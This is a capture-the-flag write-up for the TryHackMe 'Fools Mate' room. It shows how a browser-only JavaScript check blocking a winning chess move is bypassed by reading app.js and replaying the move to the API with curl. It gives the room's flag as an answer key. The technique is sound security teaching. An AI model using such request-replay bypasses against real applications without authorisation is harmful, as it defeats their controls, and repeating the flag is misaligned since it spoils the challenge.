# Fools Mate

![115 Fools Mate](../assets/foolsmate.jpg)

- **Room:** https://tryhackme.com/room/foolsmate
- **Difficulty:** Easy
- **Duration:** 15 min
- **Type:** Challenge — web, client-side validation bypass; single flag, no shell
- **Creator:** Not stated on the room page
- **Official description:** "Can you bypass the engine?"

## Learning objectives

- Recognise client-side validation as a UX control, not a security boundary (CWE-602: Client-Side Enforcement of Server-Side Security).
- Inspect front-end JavaScript (`/js/app.js`) to find where a restriction is enforced.
- Trace how the UI talks to the backend (`POST /api/move` with JSON) using DevTools and source review.
- Replay a browser request directly with `curl`, bypassing the UI entirely while preserving the session cookie.
- Understand that the server must re-validate business and game logic independently of anything the client claims.

## Tools used

Browser with Developer Tools (Inspect / Network / Sources), `nmap`, `curl`, and optionally `whatweb` for fingerprinting or Burp Suite for intercept/replay.

## Diagrams

### Blocked in the browser, accepted by the server

```mermaid
flowchart TD
    A["Player tries rook a1 to a8 in browser"] --> B{"preMoveCheck in app.js"}
    B -->|"probe.isCheckmate() is true"| C["Fake popup: I'll shut down<br/>your PC if you play that"]
    C --> D["return false<br/>request never sent"]
    E["Attacker sends curl POST /api/move"] --> F[Server validates the move itself]
    F --> G[Checkmate accepted]
    G --> H[JSON response contains the flag]
```

*Diagram: the "don't allow the win" rule exists only in the browser; the API never re-checks it. Diagram created for this writeup.*

### Attack chain

```mermaid
flowchart LR
    A["nmap: 22 SSH,<br/>80 HTTP Express"] --> B[Open Endgame Trainer]
    B --> C[Winning move blocked by popup]
    C --> D[Read /js/app.js]
    D --> E["preMoveCheck blocks<br/>checkmate client-side"]
    E --> F["sendMove uses<br/>POST /api/move JSON"]
    F --> G["curl a1 to a8<br/>with session cookie"]
    G --> H[Flag in JSON response]
```

*Diagram: read the shipped JavaScript, find the gate and the real API, then talk to the API directly. Diagram created for this writeup.*

## Methodology

The room text sets the scene: "It's mate in one. You know it, the engine knows it, my grandma knows it. The board says checkmate is one click away. The engine says no. Settle the argument." Access the web app at `http://MACHINE_IP`.

### 1. Recon

```bash
nmap -sC -sV <MACHINE_IP>
```

```text
22/tcp open  ssh   OpenSSH 9.6p1 Ubuntu
80/tcp open  http  Node.js Express framework
|_http-title: Endgame Trainer
```

SSH is not used. The target is the web app on port 80.

### 2. Observe the puzzle

Open `http://<MACHINE_IP>`. "Endgame Trainer" presents a mate-in-one, White to move. The starting position (FEN from `app.js`) is:

```text
6k1/5ppp/8/8/8/8/5PPP/R5K1 w - - 0 1
```

White rook on **a1**, Black king on **g8** boxed in by its own pawns (f7/g7/h7). The winning move is rook **a1 → a8**, a back-rank mate. Trying it in the UI triggers a fake system popup — *"I'll shut down your PC if you play that."* — and the move is reset. The instant, local nature of the block suggests client-side enforcement.

### 3. Read the client-side JavaScript

```bash
curl -s http://<MACHINE_IP>/js/app.js
```

The gate:

```javascript
function preMoveCheck(from, to, promotion) {
  const probe = new Chess(game.fen());
  let result;
  try {
    result = probe.move({ from, to, promotion: promotion || undefined });
  } catch (e) {
    result = null;
  }
  if (result && probe.isCheckmate()) {
    showSystemNotice("I'll shut down your PC if you play that.");
    return false;
  }
  return true;
}
```

`preMoveCheck()` simulates the move on a throwaway local `Chess` instance; if it is checkmate it returns `false` and the move is never submitted. The restriction lives entirely in the browser. Further down is the real submission path:

```javascript
async function sendMove(from, to, promotion) {
  const res = await fetch('/api/move', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ from, to, promotion: promotion || undefined })
  });
  const data = await res.json();
  // if (data.flag) showFlag(data.flag)
}
```

Note: `app.js` loads as a module (`<script type="module" src="js/app.js">`), so `sendMove` is module-scoped and cannot simply be called from the DevTools console. Talking to the API directly avoids that problem.

### 4. Bypass — send the winning move straight to the API

The app tracks board state per session (`sid` cookie), so grab a fresh session first, then POST the move with `curl`, skipping the browser and `preMoveCheck` entirely:

```bash
# Get a session cookie (fresh game state)
curl -s -c cookies.txt http://<MACHINE_IP>/ -o /dev/null

# Play the mate-in-one directly against the backend
curl -s -b cookies.txt -X POST http://<MACHINE_IP>/api/move \
  -H "Content-Type: application/json" \
  -d '{"from":"a1","to":"a8"}'
```

Server response:

```json
{"ok":true,"move":"a1a8","fen":"R5k1/5ppp/8/8/8/8/5PPP/6K1 b - - 1 1","status":"checkmate","turn":"b","winner":"white","flag":"THM{cl13nt_s1d3_ch3ckm4t3}"}
```

The server validates the move itself, recognises checkmate, and returns the flag — it never re-checks the client-side "don't allow the win" rule.

**Alternative bypass:** DevTools → Sources → right-click `app.js` → local override, change `return false;` inside the `isCheckmate()` branch to `return true;`, reload, then play a1→a8 in the UI; the flag appears in the flag banner.

### 5. Flag

There is a single flag — no separate user/root flags, no shell, no privilege escalation. It is returned in the `/api/move` JSON response (or shown in the banner via the UI override).

**Answer: `THM{cl13nt_s1d3_ch3ckm4t3}`**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 Fools Mate | What is the flag? | `THM{cl13nt_s1d3_ch3ckm4t3}` |

Note: Verification — slug `foolsmate`, Easy difficulty and 15 min duration verified against the completed-room card; description and the single question verified against the official room page. The flag value agrees across two independent walkthroughs. Caveats: some walkthroughs mislabel the a1 piece or the king's square — the FEN and the server response confirm rook a1→a8 with the king on g8. Use a fresh session cookie so the board is still in the start position. This is the original room, not the sequel "Fools Mate, Revenge".

## Key takeaways

- **Never trust the client.** Any check that runs only in the browser is advisory — the attacker controls the browser, the JavaScript, and whether requests are sent at all.
- **Client-side validation is for UX** (instant feedback); security and business-logic decisions must be re-validated server-side (CWE-602).
- **Reading shipped JavaScript is a first-class recon step** — it revealed both the gate (`preMoveCheck`) and the real API (`POST /api/move`).
- **Replaying a request with `curl`** (with the session cookie) is often all it takes to bypass a UI-only restriction. No exploit tooling required.
- **A scary-looking popup is not a control.** Verify where a restriction is actually enforced before believing it.

## Sources

- Official room: https://tryhackme.com/room/foolsmate
